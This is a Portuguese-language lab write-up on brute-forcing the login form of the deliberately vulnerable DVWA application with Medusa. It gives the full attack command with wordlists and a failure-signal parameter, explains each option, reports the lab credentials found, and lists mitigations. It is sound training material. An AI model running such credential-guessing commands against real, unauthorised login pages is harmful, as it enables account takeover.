# 04 — Cenário 2: Força bruta em formulário de login web (DVWA)

**Alvo:** formulário de login do **DVWA**, no mesmo IP do laboratório.

## Passo 1 — Entender a requisição do formulário
Acessei no navegador:
```
http://192.168.56.101/dvwa/login.php
```
Abri **Ferramentas de Desenvolvedor → aba Network**, submeti um login qualquer (`nic` / `123`) e inspecionei a requisição. Os campos enviados ao servidor são:
- `username`
- `password`
- `Login`

Observação prática: se a página mantém cache, dá para ver no histórico da aba Network o que foi digitado antes — já é um vazamento de informação por si só.

## Passo 2 — Reutilizar wordlists
As mesmas do Cenário 1 (`wordlists/usuarios.txt`, `wordlists/senhas.txt`).

## Passo 3 — Medusa (módulo HTTP / formulário)
```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt \
  -M http -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" -t 6
```
| Parâmetro | Como anotei no curso | Função |
|---|---|---|
| `-h` | alvo | IP do servidor |
| `-U` / `-P` | arquivos | usuários / senhas |
| `-M http` | protocolo | ataque via HTTP |
| `-m DIR:` | "Page" | caminho da página de login |
| `-m FORM:` | "form" | corpo da requisição; `^USER^`/`^PASS^` são trocados por cada linha das wordlists |
| `-m DENY-SIGNAL:` | "Fail" | frase de falha; se a resposta **não** a contiver, o login é considerado válido |
| `-t 6` | threads | 6 conexões simultâneas |

## Nota honesta sobre o DVWA (cookie + token)
Dependendo do nível de segurança do DVWA:
- **Low:** o fluxo acima costuma funcionar direto.
- **Medium/High:** o login exige **cookie de sessão** (`PHPSESSID`) e **token anti-CSRF** (`user_token`) que muda a cada carregamento da página. Nesses casos é preciso capturar o cookie e tratar o token (ferramentas como Hydra com `http-post-form`, Burp Suite ou um script dedicado lidam melhor com isso).

Registro isso para **não** passar a ideia de que o comando funciona em qualquer configuração sem ajuste.

## Resultado (meu lab)
Credenciais válidas encontradas: **`admin` / `password`**.

## Vulnerabilidade e mitigação (resumo)
- **Causa raiz:** credenciais padrão + formulário sem proteção contra automação.
- **Mitigação:** MFA, CAPTCHA após N falhas, atraso progressivo, token anti-CSRF, monitoramento de tentativas. (Completo em `06-mitigacoes.md`.)
